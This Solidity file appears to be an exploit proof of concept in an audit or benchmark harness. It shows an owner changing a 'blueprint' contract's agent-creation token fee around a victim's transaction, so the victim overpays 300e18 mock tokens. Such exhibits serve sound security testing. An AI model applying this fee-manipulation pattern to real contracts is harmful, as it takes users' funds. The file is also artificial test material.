// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9109_L11_r2 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    address constant OWNER_ATTACKER = address(0xDEAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);
        _impact("specific_timing", 1);
        _impact("excess_charged", 300e18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _attacker(OWNER_ATTACKER);

        // Initial protocol configuration by original owner (address(this))
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Transfer ownership to the owner-attacker
        blueprint.transferOwnership(OWNER_ATTACKER);

        mockToken.mint(VICTIM, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Raise cost to 400e18
        vm.prank(OWNER_ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), 400e18);

        // Victim's pending tx executes at raised cost
        bytes32 projectId1 = keccak256("victimProject");
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(projectId1, "proposal", address(0), "server", address(mockToken));

        // Lower cost back to 100e18
        vm.prank(OWNER_ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker creates cheaply
        bytes32 projectId2 = keccak256("attackerProject");
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(projectId2, "proposal", address(0), "server", address(mockToken));

        // Assert harmful outcome: victim paid 400e18 (300e18 excess over agreed 100e18)
        assertEq(mockToken.balanceOf(VICTIM), 600e18, "victim should have paid 400e18");
        assertEq(mockToken.balanceOf(ATTACKER), 900e18, "attacker should have paid 100e18");
        assertEq(mockToken.balanceOf(VICTIM), 1000e18 - 400e18, "victim excess loss not demonstrated");
    }
}

